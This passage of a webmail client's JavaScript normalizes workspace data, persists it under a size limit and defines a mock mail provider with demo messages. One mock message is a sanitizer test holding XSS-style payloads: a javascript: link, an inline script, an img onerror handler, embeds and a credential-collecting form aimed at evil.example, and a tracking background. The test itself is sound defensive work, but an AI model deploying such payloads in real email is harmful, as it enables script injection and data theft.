      if (!isPlainObject(rawContact)) return;
      var contactId = asTrimmedString(rawContact.id);
      if (!contactId) return;
      var emails = normalizeContactEmails(rawContact.emails);
      var displayName = asTrimmedString(rawContact.displayName).slice(0, 120);
      if (!displayName) {
        var combinedName = (asTrimmedString(rawContact.firstName) + ' ' + asTrimmedString(rawContact.lastName)).trim();
        displayName = combinedName || emails[0] || '';
      }
      normalizedContacts.push({
        id: contactId,
        displayName: displayName.slice(0, 120),
        firstName: asTrimmedString(rawContact.firstName).slice(0, 80),
        lastName: asTrimmedString(rawContact.lastName).slice(0, 80),
        emails: emails,
        phone: asTrimmedString(rawContact.phone).slice(0, 40),
        company: asTrimmedString(rawContact.company).slice(0, 120),
        jobTitle: asTrimmedString(rawContact.jobTitle).slice(0, 120),
        notes: asString(rawContact.notes).slice(0, 1000),
        updatedAt: asTrimmedString(rawContact.updatedAt) || nowIsoString()
      });
    });
    return dedupeById(normalizedContacts).slice(0, WORKSPACE_MAX_CONTACTS);
  }

  function normalizeAttachmentRows(rawAttachments) {
    if (!Array.isArray(rawAttachments)) return [];
    var normalizedAttachments = [];
    rawAttachments.forEach(function (rawAttachment) {
      if (!isPlainObject(rawAttachment)) return;
      var attachmentUrl = asTrimmedString(rawAttachment.url);
      var attachmentName = asTrimmedString(rawAttachment.name).slice(0, 200) || 'attachment';
      if (!attachmentUrl) return;
      normalizedAttachments.push({
        name: attachmentName,
        url: attachmentUrl,
        size: Math.max(0, Math.round(asNonNegativeNumber(rawAttachment.size, 0))),
        type: asTrimmedString(rawAttachment.type).slice(0, 120) || 'application/octet-stream'
      });
    });
    return normalizedAttachments.slice(0, 20);
  }

  function normalizeDrafts(rawDrafts, profiles) {
    if (!Array.isArray(rawDrafts)) return [];
    var knownProfileIds = {};
    profiles.forEach(function (profile) { knownProfileIds[profile.id] = true; });
    var fallbackProfileId = profiles.length ? profiles[0].id : '';
    var normalizedDrafts = [];
    rawDrafts.forEach(function (rawDraft) {
      if (!isPlainObject(rawDraft)) return;
      var draftId = asTrimmedString(rawDraft.id);
      if (!draftId) return;
      var profileId = asTrimmedString(rawDraft.mailboxProfileId);
      if (!knownProfileIds[profileId]) profileId = fallbackProfileId;
      if (!profileId) return;
      var bodyHtml = asString(rawDraft.bodyHtml).slice(0, WORKSPACE_MAX_DRAFT_BYTES);
      normalizedDrafts.push({
        id: draftId,
        mailboxProfileId: profileId,
        to: normalizeRecipientList(rawDraft.to),
        cc: normalizeRecipientList(rawDraft.cc),
        bcc: normalizeRecipientList(rawDraft.bcc),
        subject: asTrimmedString(rawDraft.subject).slice(0, 250),
        bodyHtml: bodyHtml,
        bodyText: asString(rawDraft.bodyText).slice(0, WORKSPACE_MAX_DRAFT_BYTES),
        attachments: normalizeAttachmentRows(rawDraft.attachments),
        inReplyTo: asTrimmedString(rawDraft.inReplyTo),
        references: asTrimmedString(rawDraft.references),
        updatedAt: asTrimmedString(rawDraft.updatedAt) || nowIsoString()
      });
    });
    return dedupeById(normalizedDrafts)
      .sort(function (firstDraft, secondDraft) { return secondDraft.updatedAt > firstDraft.updatedAt ? 1 : -1; })
      .slice(0, WORKSPACE_MAX_DRAFTS);
  }

  function normalizeSyncState(rawSyncState, profiles) {
    if (!isPlainObject(rawSyncState)) return {};
    var knownProfileIds = {};
    profiles.forEach(function (profile) { knownProfileIds[profile.id] = true; });
    var normalizedSyncState = {};
    Object.keys(rawSyncState).forEach(function (profileId) {
      if (!knownProfileIds[profileId]) return;
      var rawFolderState = rawSyncState[profileId];
      if (!isPlainObject(rawFolderState)) return;
      var folderState = {};
      Object.keys(rawFolderState).forEach(function (folderPath) {
        var rawEntry = rawFolderState[folderPath];
        if (!isPlainObject(rawEntry)) return;
        folderState[folderPath] = {
          uidValidity: asNonNegativeNumber(rawEntry.uidValidity, 0),
          lastSyncedUid: asNonNegativeNumber(rawEntry.lastSyncedUid, 0),
          lastSyncAt: asTrimmedString(rawEntry.lastSyncAt)
        };
      });
      normalizedSyncState[profileId] = folderState;
    });
    return normalizedSyncState;
  }

  function normalizePreferences(rawPreferences) {
    var source = isPlainObject(rawPreferences) ? rawPreferences : {};
    var allowedPageSizes = { 25: true, 50: true, 100: true };
    var allowedRefreshSeconds = { 0: true, 60: true, 120: true, 300: true };
    var requestedPageSize = parseInt(source.pageSize, 10);
    var requestedRefreshSeconds = parseInt(source.autoRefreshSeconds, 10);
    return {
      blockRemoteImages: source.blockRemoteImages === undefined ? true : !!source.blockRemoteImages,
      pageSize: allowedPageSizes[requestedPageSize] ? requestedPageSize : DEFAULT_PAGE_SIZE,
      autoRefreshSeconds: allowedRefreshSeconds[requestedRefreshSeconds] ? requestedRefreshSeconds : 0,
      signatureOnReply: source.signatureOnReply === undefined ? true : !!source.signatureOnReply,
      confirmBeforeDelete: source.confirmBeforeDelete === undefined ? true : !!source.confirmBeforeDelete
    };
  }

  function normalizeWorkspace(rawValue) {
    var defaults = createDefaultWorkspace();
    var source = isPlainObject(rawValue) ? rawValue : {};
    var normalized = cloneJson(defaults);

    var sourceWorkspace = isPlainObject(source.workspace) ? source.workspace : {};
    normalized.workspace.title = asTrimmedString(sourceWorkspace.title).slice(0, 120) || defaults.workspace.title;
    normalized.workspace.timezone = asTrimmedString(sourceWorkspace.timezone).slice(0, 60) || defaults.workspace.timezone;
    normalized.workspace.theme = (sourceWorkspace.theme === 'dark' || sourceWorkspace.theme === 'auto' || sourceWorkspace.theme === 'light')
      ? sourceWorkspace.theme : 'light';

    var sourceProfiles = Array.isArray(source.mailboxProfiles) ? normalizeMailboxProfiles(source.mailboxProfiles) : defaults.mailboxProfiles;
    if (sourceProfiles.length === 0) sourceProfiles = defaults.mailboxProfiles;
    normalized.mailboxProfiles = sourceProfiles;

    var sourceIdentities = Array.isArray(source.identities) ? normalizeIdentities(source.identities, sourceProfiles) : defaults.identities;
    normalized.identities = sourceIdentities;

    normalized.signatures = Array.isArray(source.signatures) ? normalizeSignatures(source.signatures) : defaults.signatures;
    normalized.templates = Array.isArray(source.templates) ? normalizeTemplates(source.templates) : defaults.templates;
    normalized.contacts = Array.isArray(source.contacts) ? normalizeContacts(source.contacts) : defaults.contacts;
    normalized.drafts = Array.isArray(source.drafts) ? normalizeDrafts(source.drafts, sourceProfiles) : defaults.drafts;
    normalized.syncState = normalizeSyncState(source.syncState, sourceProfiles);
    normalized.preferences = normalizePreferences(source.preferences);

    var sourceUi = isPlainObject(source.ui) ? source.ui : {};
    var requestedProfileId = asTrimmedString(sourceUi.lastMailboxProfileId);
    var profileExists = sourceProfiles.some(function (profile) { return profile.id === requestedProfileId; });
    normalized.ui = {
      lastMailboxProfileId: profileExists ? requestedProfileId : sourceProfiles[0].id,
      lastFolderPath: asTrimmedString(sourceUi.lastFolderPath),
      density: 'comfortable'
    };

    normalized.mailboxProfiles.forEach(function (profile) {
      if (!profile.defaultIdentityId) {
        var matchingIdentity = normalized.identities.find(function (identity) { return identity.mailboxProfileId === profile.id; });
        if (matchingIdentity) profile.defaultIdentityId = matchingIdentity.id;
      }
    });

    normalized.version = WORKSPACE_SCHEMA_VERSION;
    return normalized;
  }

  /* ── Workspace selectors ────────────────────────────────── */
  function getActiveMailboxProfile() {
    if (!workspaceState) return null;
    var profile = workspaceState.mailboxProfiles.find(function (candidate) { return candidate.id === activeMailboxProfileId; });
    return profile || workspaceState.mailboxProfiles[0] || null;
  }

  function getProfileIdentity(profileId) {
    if (!workspaceState) return null;
    var profile = workspaceState.mailboxProfiles.find(function (candidate) { return candidate.id === profileId; });
    if (!profile) return null;
    var identity = workspaceState.identities.find(function (candidate) { return candidate.id === profile.defaultIdentityId; });
    if (identity) return identity;
    identity = workspaceState.identities.find(function (candidate) { return candidate.mailboxProfileId === profileId; });
    return identity || null;
  }

  function getActiveIdentity() {
    var profile = getActiveMailboxProfile();
    return profile ? getProfileIdentity(profile.id) : null;
  }

  function getDefaultSignatureId() {
    if (!workspaceState || !workspaceState.signatures.length) return '';
    var defaultSignature = workspaceState.signatures.find(function (signature) { return signature.isDefault; });
    return defaultSignature ? defaultSignature.id : workspaceState.signatures[0].id;
  }

  function getPreferredSignatureIdForIdentity(identity) {
    if (identity && identity.signatureId) {
      var found = workspaceState.signatures.find(function (signature) { return signature.id === identity.signatureId; });
      if (found) return found.id;
    }
    return getDefaultSignatureId();
  }

  function getActiveProfileDrafts() {
    if (!workspaceState || !activeMailboxProfileId) return [];
    return workspaceState.drafts.filter(function (draft) { return draft.mailboxProfileId === activeMailboxProfileId; });
  }

  function getFolderByPath(folderPath) {
    return folderList.find(function (folder) { return folder.path === folderPath; }) || null;
  }

  function getFolderRoleByPath(folderPath) {
    var folder = getFolderByPath(folderPath);
    return folder ? folder.role : '';
  }

  /* ── Size guard and persistence ─────────────────────────── */
  function estimateWorkspaceBytes(serializedJson) {
    var jsonText = typeof serializedJson === 'string' ? serializedJson : JSON.stringify(workspaceState || {});
    if (typeof TextEncoder !== 'undefined') {
      try { return new TextEncoder().encode(jsonText).length; } catch (error) { /* fall through */ }
    }
    return jsonText.length;
  }

  function runWorkspaceTransaction(mutationFunction) {
    if (!workspaceState) return false;
    var snapshotJson = JSON.stringify(workspaceState);
    try {
      mutationFunction();
    } catch (error) {
      workspaceState = JSON.parse(snapshotJson);
      console.warn('[WMC] workspace transaction failed', normalizeErrorCode(error));
      showToast('The change could not be applied.', 'error');
      return false;
    }
    var afterJson = JSON.stringify(workspaceState);
    var afterBytes = estimateWorkspaceBytes(afterJson);
    if (afterBytes > WORKSPACE_HARD_LIMIT_BYTES) {
      workspaceState = JSON.parse(snapshotJson);
      showErrorBanner('This change would exceed the 1 MiB record limit (' + formatBytes(afterBytes) + '). Remove drafts, templates or signatures first.');
      showToast('Change blocked: workspace would exceed 1 MiB.', 'error');
      return false;
    }
    if (afterBytes >= WORKSPACE_WARN_BYTES) {
      var warningStep = Math.floor(afterBytes / (50 * 1024));
      if (warningStep > budgetWarningThresholdReached) {
        budgetWarningThresholdReached = warningStep;
        showToast('Workspace value is ' + formatBytes(afterBytes) + ' of the 1 MiB limit. Consider trimming drafts or signatures.', 'warning');
      }
    }
    scheduleWorkspacePersist();
    return true;
  }

  function scheduleWorkspacePersist() {
    if (persistTimerHandle) clearTimeout(persistTimerHandle);
    persistTimerHandle = setTimeout(function () {
      persistTimerHandle = 0;
      persistWorkspaceNow();
    }, 250);
  }

  function persistWorkspaceNow() {
    if (!workspaceState) return false;
    var jsonText = JSON.stringify(workspaceState);
    if (jsonText === lastPersistedWorkspaceJson) return true;
    if (estimateWorkspaceBytes(jsonText) > WORKSPACE_HARD_LIMIT_BYTES) {
      showErrorBanner('The workspace value exceeds the 1 MiB record limit and was not saved.');
      return false;
    }
    lastStagedWorkspaceJson = jsonText;
    lastPersistedWorkspaceJson = jsonText;
    try {
      if (window.tool && typeof window.tool.setValue === 'function') window.tool.setValue(JSON.parse(jsonText));
    } catch (error) {
      console.warn('[WMC] workspace persist failed', normalizeErrorCode(error));
      return false;
    }
    return true;
  }

  function handleExternalWorkspaceValue(incomingValue) {
    var incomingJson = JSON.stringify(incomingValue || {});
    if (incomingJson === lastStagedWorkspaceJson) return;
    workspaceState = normalizeWorkspace(incomingValue);
    lastStagedWorkspaceJson = incomingJson;
    lastPersistedWorkspaceJson = incomingJson;
    if (!isBooted) return;
    activeMailboxProfileId = workspaceState.ui.lastMailboxProfileId || (workspaceState.mailboxProfiles[0] ? workspaceState.mailboxProfiles[0].id : '');
    renderProfileSelect();
    applyTheme();
    updateBuildBadgeAndStaticUi();
    reloadActiveMailboxView();
    showToast('Mailbox workspace updated from another session.', 'info');
  }

  /* ── Icons (static, self-contained) ─────────────────────── */
  var ICON_SVG = {
    inbox: '<svg viewBox="0 0 24 24" width="17" height="17" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M4 13l2.6-7.4A2 2 0 0 1 8.5 4.4h7a2 2 0 0 1 1.9 1.2L20 13v4a2 2 0 0 1-2 2H6a2 2 0 0 1-2-2z"></path><path d="M4 13h4.5l1.2 2.2h4.6L15.5 13H20"></path></svg>',
    sent: '<svg viewBox="0 0 24 24" width="17" height="17" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M21 4L3 11l7 2.4L12.4 21z"></path><path d="M10 13.4L21 4"></path></svg>',
    drafts: '<svg viewBox="0 0 24 24" width="17" height="17" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M6.5 3.5h7l4.5 4.5V20a1.5 1.5 0 0 1-1.5 1.5h-10A1.5 1.5 0 0 1 5 20V5a1.5 1.5 0 0 1 1.5-1.5z"></path><path d="M13.5 3.5V8H18M8.5 12h7M8.5 16h5"></path></svg>',
    archive: '<svg viewBox="0 0 24 24" width="17" height="17" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><rect x="3.5" y="4.5" width="17" height="4" rx="1"></rect><path d="M5 8.5V19a1.5 1.5 0 0 0 1.5 1.5h11A1.5 1.5 0 0 0 19 19V8.5M10 12.5h4"></path></svg>',
    spam: '<svg viewBox="0 0 24 24" width="17" height="17" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M12 4l9 15.5H3z"></path><path d="M12 10v4M12 16.8v.2"></path></svg>',
    trash: '<svg viewBox="0 0 24 24" width="17" height="17" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M4 7h16M9 7V5h6v2M6.5 7l1 12h9l1-12M10 11v5M14 11v5"></path></svg>',
    custom: '<svg viewBox="0 0 24 24" width="17" height="17" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M3.5 7a2 2 0 0 1 2-2h4l2 2h7a2 2 0 0 1 2 2v8a2 2 0 0 1-2 2h-13a2 2 0 0 1-2-2z"></path></svg>',
    starOutline: '<svg viewBox="0 0 24 24" width="15" height="15" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linejoin="round"><path d="M12 3.6l2.6 5.3 5.9.8-4.3 4.1 1.1 5.8L12 16.9l-5.3 2.7 1.1-5.8L3.5 9.7l5.9-.8z"></path></svg>',
    starFilled: '<svg viewBox="0 0 24 24" width="15" height="15" fill="currentColor" stroke="currentColor" stroke-width="1.2" stroke-linejoin="round"><path d="M12 3.6l2.6 5.3 5.9.8-4.3 4.1 1.1 5.8L12 16.9l-5.3 2.7 1.1-5.8L3.5 9.7l5.9-.8z"></path></svg>',
    attachment: '<svg viewBox="0 0 24 24" width="13" height="13" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M20 11.5l-8.2 8.2a5 5 0 0 1-7.1-7.1l8.5-8.5a3.4 3.4 0 0 1 4.8 4.8l-8.4 8.4a1.8 1.8 0 0 1-2.6-2.6l7.7-7.7"></path></svg>'
  };

  /* ── Provider interface (INV-2, INV-4) ──────────────────── */
  var providerAdapters = {};

  function registerProviderAdapter(adapter) {
    if (!adapter || !adapter.descriptor || !adapter.descriptor.id) return;
    providerAdapters[adapter.descriptor.id] = adapter;
  }

  function getProviderDescriptor(providerId) {
    var adapter = providerAdapters[providerId];
    return adapter ? adapter.descriptor : null;
  }

  function getProviderCapability(providerId, capabilityKey) {
    var descriptor = getProviderDescriptor(providerId);
    if (!descriptor || !descriptor.capabilities) return { supported: false, reason: 'connector-not-configured' };
    var capability = descriptor.capabilities[capabilityKey];
    if (!capability) return { supported: false, reason: 'no-api-method' };
    return capability;
  }

  function isProviderOperationSupported(providerId, operationName) {
    return !!getProviderCapability(providerId, operationName).supported;
  }

  function capabilityUnavailableMessage(providerId, operationName) {
    var capability = getProviderCapability(providerId, operationName);
    var reasonKey = capability.reason || 'connector-not-configured';
    var reasonText = CAPABILITY_REASON_MESSAGES[reasonKey] || reasonKey;
    return 'Unavailable - ' + reasonText + '.';
  }

  function providerCall(providerId, operationName, params, callback) {
    var done = typeof callback === 'function' ? callback : function () {};
    var callbackCalled = false;
    function finish(errorCode, result) {
      if (callbackCalled) return;
      callbackCalled = true;
      done(errorCode || null, result);
    }
    var adapter = providerAdapters[providerId];
    if (!adapter) { finish('not_configured', null); return; }
    if (PROVIDER_OPERATION_LIST.indexOf(operationName) === -1) {
      finish('invalid_input', { message: 'Unknown operation: ' + operationName });
      return;
    }
    var capability = getProviderCapability(providerId, operationName);
    if (!capability.supported) {
      finish('capability_unsupported', { capability: operationName, reason: capability.reason || 'connector-not-configured' });
      return;
    }
    var callParams = Object.assign({}, isPlainObject(params) ? params : {});
    var connectionId = asTrimmedString(callParams.connectionId);
    delete callParams.connectionId;
    if (operationName !== 'listConnections' && providerId !== 'mock' && !connectionId) {
      finish('not_connected', { message: 'No connection id supplied.' });
      return;
    }
    try {
      adapter.call(operationName, connectionId, callParams, finish);
    } catch (error) {
      console.warn('[WMC] providerCall threw', providerId, operationName, normalizeErrorCode(error));
      finish('internal_error', null);
    }
  }

  /* ── Mock provider (demo and test data only - never production) ── */
  function createMockProvider() {
    var mockConnections = [
      { connectionId: 'mock-connection-1', provider: 'mock', label: 'Demo mailbox (mock)', accountName: 'alex@example.com', status: 'connected', scopes: [] },
      { connectionId: 'mock-connection-2', provider: 'mock', label: 'Team mailbox (mock)', accountName: 'team@example.com', status: 'connected', scopes: [] }
    ];
    var tinyPngDataUrl = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==';
    var renewalSummaryText = 'Renewal summary\n\nDomain: example.com\nSecond domain: example.org\nMailboxes: 12\nQuota per mailbox: 5 GB\nRenewal date: 2027-01-15\nApproval by: 2026-12-28';
    var invoiceText = 'Invoice 2026-12\n\nLine 1: Hosted email - 12 mailboxes\nLine 2: Domain renewal - 2 domains\nTotal: due on receipt';

    function hoursAgoIso(hoursAgo) {
      return new Date(Date.now() - (hoursAgo * 3600 * 1000)).toISOString();
    }
    function daysAgoIso(daysAgo) {
      return new Date(Date.now() - (daysAgo * 24 * 3600 * 1000)).toISOString();
    }

    var mockMessages = [
      {
        folder: 'INBOX', uid: '101', messageId: '<msg-101@example.com>', inReplyTo: '', references: '',
        from: { name: 'Jordan Lee', email: 'jordan.lee@example.com' },
        to: [{ name: 'Alex Carter', email: 'alex@example.com' }],
        cc: [], bcc: [],
        subject: 'Q1 hosting renewal - domain list attached',
        date: hoursAgoIso(2), size: 48213, isRead: false, isFlagged: false,
        attachments: [
          { id: 'att-101-1', name: 'renewal-summary.txt', type: 'text/plain', size: renewalSummaryText.length, url: 'data:text/plain;charset=utf-8,' + encodeURIComponent(renewalSummaryText) },
          { id: 'att-101-2', name: 'brand-mark.png', type: 'image/png', size: 68, url: tinyPngDataUrl },
          { id: 'att-101-3', name: 'renewal-form.html', type: 'text/html', size: 120, url: 'data:text/html;charset=utf-8,' + encodeURIComponent('<p>Renewal form preview placeholder</p>') }
        ],
        html: '<h2 style="margin:0 0 12px;font-size:20px;color:#0f172a;">Q1 hosting renewal</h2>' +
          '<p>Hello Alex,</p>' +
          '<p>The <strong>Q1 hosting renewal</strong> is ready for review. The summary is attached; the key points are below.</p>' +
          '<ul><li>12 mailboxes across 2 domains</li><li>Renewal date: 15 January 2027</li><li>Quota: 5 GB per mailbox</li></ul>' +
          '<table border="1" cellpadding="8" cellspacing="0" style="border-collapse:collapse;width:100%;max-width:520px;font-size:14px;"><thead><tr style="background-color:#f1f5f9;"><th align="left">Item</th><th align="left">Value</th></tr></thead><tbody><tr><td>Domains</td><td>example.com, example.org</td></tr><tr><td>Seats</td><td>12</td></tr><tr><td>Approval by</td><td>28 December 2026</td></tr></tbody></table>' +
          '<p>Review the renewal page at <a href="https://example.com/renewals">example.com/renewals</a> or reply to this message.</p>' +
          '<p>Thank you,<br><strong>Jordan Lee</strong><br>Operations Lead, Example Retail Group</p>',
        text: 'Hello Alex, the Q1 hosting renewal is ready for review. 12 mailboxes across 2 domains. Renewal date 15 January 2027. Approval by 28 December 2026. Thank you, Jordan Lee.'
      },
      {
        folder: 'INBOX', uid: '102', messageId: '<msg-102@example.org>', inReplyTo: '', references: '',
        from: { name: 'Sam Rivera', email: 'sam.rivera@example.org' },
        to: [{ name: 'Alex Carter', email: 'alex@example.com' }],
        cc: [], bcc: [],
        subject: 'Product update: faster mailbox search',
        date: hoursAgoIso(7), size: 28644, isRead: true, isFlagged: false,
        attachments: [],
        html: '<div style="max-width:640px;font-family:Arial,sans-serif;color:#1e293b;font-size:15px;line-height:1.55;">' +
          '<img src="https://images.example.com/product-update.png" alt="Product update banner" width="600" height="160" style="border-radius:8px;">' +
          '<h2 style="margin:16px 0 8px;">Faster mailbox search</h2>' +
          '<p>This month we improved message search in the webmail client.</p>' +
          '<ul><li>Instant filtering by sender</li><li>Search inside the current folder</li><li>Clear results with one click</li></ul>' +
          '<p><a href="https://example.com/whats-new">Read the full release notes</a></p>' +
          '<p style="color:#64748b;font-size:12px;">You received this update because you subscribed to product news.</p></div>',
        text: 'Faster mailbox search. This month we improved message search in the webmail client. Instant filtering by sender. Search inside the current folder. Read the full release notes at example.com/whats-new.'
      },
      {
        folder: 'INBOX', uid: '103', messageId: '<msg-103@example.net>', inReplyTo: '', references: '',
        from: { name: 'Morgan Patel', email: 'morgan.patel@example.net' },
        to: [{ name: 'Alex Carter', email: 'alex@example.com' }],
        cc: [], bcc: [],
        subject: 'Security test message - do not trust',
        date: hoursAgoIso(20), size: 9982, isRead: false, isFlagged: true,
        attachments: [],
        html: '<h2>Security test message</h2>' +
          '<p>This is a sanitizer test message. The safe text should remain visible.</p>' +
          '<p><a href="https://example.com/security">Security guide</a> - <a href="mailto:security@example.com">Email security</a> - <a href="javascript:window.parent.__wmcXssProbe=bad">bad javascript link</a> - <a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">bad data link</a></p>' +
          '<' + 'script>window.parent.__wmcXssProbe="script";<' + '/script>' +
          '<img src="x" onerror="window.parent.__wmcXssProbe=img" alt="Broken image handler">' +
          '<iframe src="https://evil.example/"></iframe>' +
          '<object data="https://evil.example/x.swf"></object>' +
          '<embed src="https://evil.example/x.swf">' +
          '<form action="https://evil.example/collect"><input name="email" value="alex@example.com"><button>Steal</button></form>' +
          '<style>body{position:fixed;top:0;left:0;background:url(https://evil.example/tracker.png)}</style>' +
          '<div style="position:fixed;top:0;left:0;width:100%;height:100%;background-color:red;">Overlay attempt</div>' +
          '<p><strong>End of security test message.</strong></p>',
        text: 'Security test message. This is a sanitizer test message. The safe text should remain visible. Security guide. Email security. End of security test message.'
      },
      {
        folder: 'INBOX', uid: '104', messageId: '<msg-104@example.com>', inReplyTo: '', references: '',
        from: { name: 'Casey Nguyen', email: 'casey.nguyen@example.com' },
        to: [{ name: 'Alex Carter', email: 'alex@example.com' }],
        cc: [{ name: 'Morgan Patel', email: 'morgan.patel@example.net' }], bcc: [],
        subject: 'Team offsite agenda (draft)',
        date: daysAgoIso(1), size: 15420, isRead: true, isFlagged: false,
        attachments: [],
        html: '<p>Hi team,</p><p>Here is the draft agenda for the January offsite:</p>' +
          '<ol><li>9:00 - Welcome and quarterly review</li><li>10:30 - Product roadmap workshop</li><li>13:00 - Lunch</li><li>14:00 - Customer support improvements</li></ol>' +
          '<p>Please send additions by Friday.</p><p>Thanks,<br>Casey</p>',
        text: 'Hi team, here is the draft agenda for the January offsite: 9:00 Welcome and quarterly review. 10:30 Product roadmap workshop. 13:00 Lunch. 14:00 Customer support improvements. Please send additions by Friday. Thanks, Casey.'
      },
      {
        folder: 'INBOX', uid: '105', messageId: '<msg-105@example.com>', inReplyTo: '', references: '',
        from: { name: 'Design Team', email: 'design@example.com' },
        to: [{ name: 'Alex Carter', email: 'alex@example.com' }],
        cc: [], bcc: [],
        subject: 'Inline logo sample for the newsletter header',
        date: daysAgoIso(2), size: 9120, isRead: true, isFlagged: false,
        attachments: [],
        inlineImages: { 'brand-logo@example.com': tinyPngDataUrl },
        html: '<p>Hello Alex,</p><p>Here is the new brand mark for the newsletter header:</p>' +
          '<p><img src="cid:brand-logo@example.com" alt="Brand logo" width="48" height="48"></p>' +
          '<p>Let us know what you think.</p>',
        text: 'Hello Alex, here is the new brand mark for the newsletter header. Let us know what you think.'
      },
      {
        folder: 'Sent', uid: '201', messageId: '<msg-201@example.com>', inReplyTo: '<msg-101@example.com>', references: '<msg-101@example.com>',
        from: { name: 'Alex Carter', email: 'alex@example.com' },
        to: [{ name: 'Jordan Lee', email: 'jordan.lee@example.com' }],
        cc: [], bcc: [],
        subject: 'Re: Q1 hosting renewal - domain list attached',
        date: hoursAgoIso(1), size: 6400, isRead: true, isFlagged: false,
        attachments: [],
        html: '<p>Hi Jordan,</p><p>Thanks for the summary. I will review the renewal page today and confirm the seat count before 28 December.</p><p>Best regards,<br>Alex</p>',
        text: 'Hi Jordan, thanks for the summary. I will review the renewal page today and confirm the seat count before 28 December. Best regards, Alex.'
      },
      {
        folder: 'Archive', uid: '301', messageId: '<msg-301@example.net>', inReplyTo: '', references: '',
        from: { name: 'Billing', email: 'billing@example.net' },
        to: [{ name: 'Alex Carter', email: 'alex@example.com' }],
        cc: [], bcc: [],
        subject: 'Invoice 2026-12 is available',
        date: daysAgoIso(5), size: 34200, isRead: true, isFlagged: false,
        attachments: [
          { id: 'att-301-1', name: 'invoice-2026-12.txt', type: 'text/plain', size: invoiceText.length, url: 'data:text/plain;charset=utf-8,' + encodeURIComponent(invoiceText) },
          { id: 'att-301-2', name: 'invoice-2026-12.pdf', type: 'application/pdf', size: 1024, url: 'data:application/pdf;base64,JVBERi0xLjQKJcOkw7zDtsOfCg==' }
        ],
        html: '<p>Hello,</p><p>Your invoice for December 2026 is attached to this message. The amount is due on receipt.</p><p>Thank you for your business.</p>',
        text: 'Hello, your invoice for December 2026 is attached to this message. The amount is due on receipt. Thank you for your business.'
      },
      {
        folder: 'Junk', uid: '401', messageId: '<msg-401@example.biz>', inReplyTo: '', references: '',
        from: { name: 'Promo Center', email: 'promo@example.biz' },
        to: [{ name: 'Alex Carter', email: 'alex@example.com' }],
        cc: [], bcc: [],
        subject: 'You have won a prize - claim now',
        date: daysAgoIso(3), size: 7200, isRead: false, isFlagged: false,
        attachments: [],
        html: '<p><strong>Congratulations!</strong> You have been selected for a special offer.</p><p><a href="https://spam.example.biz/claim">Claim your prize now</a></p>',
        text: 'Congratulations! You have been selected for a special offer. Claim your prize now.'
      },
      {
        folder: 'Trash', uid: '501', messageId: '<msg-501@example.com>', inReplyTo: '', references: '',
        from: { name: 'Old Contact', email: 'old.contact@example.com' },
        to: [{ name: 'Alex Carter', email: 'alex@example.com' }],
        cc: [], bcc: [],
        subject: 'Old project thread',
        date: daysAgoIso(20), size: 4800, isRead: true, isFlagged: false,
        attachments: [],
        html: '<p>This thread was moved to Trash during clean-up.</p>',
        text: 'This thread was moved to Trash during clean-up.'
      },
      {
        folder: 'Team', uid: '601', messageId: '<msg-601@example.com>', inReplyTo: '', references: '',
        from: { name: 'Priya Shah', email: 'priya.shah@example.com' },
        to: [{ name: 'Alex Carter', email: 'alex@example.com' }],
        cc: [], bcc: [],
        subject: 'Release checklist for January',
        date: daysAgoIso(2), size: 12100, isRead: true, isFlagged: false,
        attachments: [],
        html: '<p>Hi Alex,</p><p>Here is the release checklist for January:</p><ul><li>Confirm mailbox migration window</li><li>Update DNS records</li><li>Verify App Password policy with the team</li></ul><p>Thank you,<br>Priya</p>',
        text: 'Hi Alex, here is the release checklist for January: confirm mailbox migration window, update DNS records, verify App Password policy with the team. Thank you, Priya.'
      }
    ];
    var mockFolders = [
      { path: 'INBOX', name: 'Inbox', role: 'inbox' },
      { path: 'Sent', name: 'Sent', role: 'sent' },
      { path: 'Drafts', name: 'Drafts', role: 'drafts' },
      { path: 'Archive', name: 'Archive', role: 'archive' },
      { path: 'Junk', name: 'Spam', role: 'spam' },
      { path: 'Trash', name: 'Trash', role: 'trash' },
      { path: 'Team', name: 'Team', role: 'custom' }
    ];
    var nextUidCounter = 1000;

    function findMessage(folderPath, uid) {
      return mockMessages.find(function (message) {
        return message.folder === folderPath && String(message.uid) === String(uid);
      }) || null;
    }

    function headerFromMessage(message) {
      return {
        uid: message.uid,
        messageId: message.messageId,
        inReplyTo: message.inReplyTo || '',
        references: message.references || '',
        from: { name: message.from.name, email: message.from.email },
        to: cloneJson(message.to || []),
        cc: cloneJson(message.cc || []),
        subject: message.subject,
        date: message.date,
        size: message.size,
        isRead: !!message.isRead,
        isFlagged: !!message.isFlagged,
        hasAttachments: (message.attachments || []).length > 0,
        attachmentCount: (message.attachments || []).length,
        preview: snippetOf(message.text || htmlToPlainText(message.html || ''), 170)
      };
    }

    function foldersWithCounts() {
      return mockFolders.map(function (folder) {
        var folderMessages = mockMessages.filter(function (message) { return message.folder === folder.path; });
        var unreadCount = folderMessages.filter(function (message) { return !message.isRead; }).length;
        return {
          path: folder.path,
          name: folder.name,
          role: folder.role,
          unreadCount: unreadCount,
          totalCount: folderMessages.length
        };
      });
    }

    function sortByDateDescending(firstMessage, secondMessage) {
      return secondMessage.date > firstMessage.date ? 1 : -1;
    }

    function connectionForId(connectionId) {
      return mockConnections.find(function (connection) { return connection.connectionId === connectionId; }) || mockConnections[0];
    }

    function respond(handler) {
      setTimeout(function () {
        try { handler(); } catch (error) { console.warn('[WMC] mock provider handler failed', normalizeErrorCode(error)); }
      }, 30);
    }

    function capabilitiesMap() {
      var capabilities = {};
      PROVIDER_CAPABILITY_KEYS.forEach(function (capabilityKey) {
        capabilities[capabilityKey] = { supported: false, reason: 'connector-not-configured' };
      });
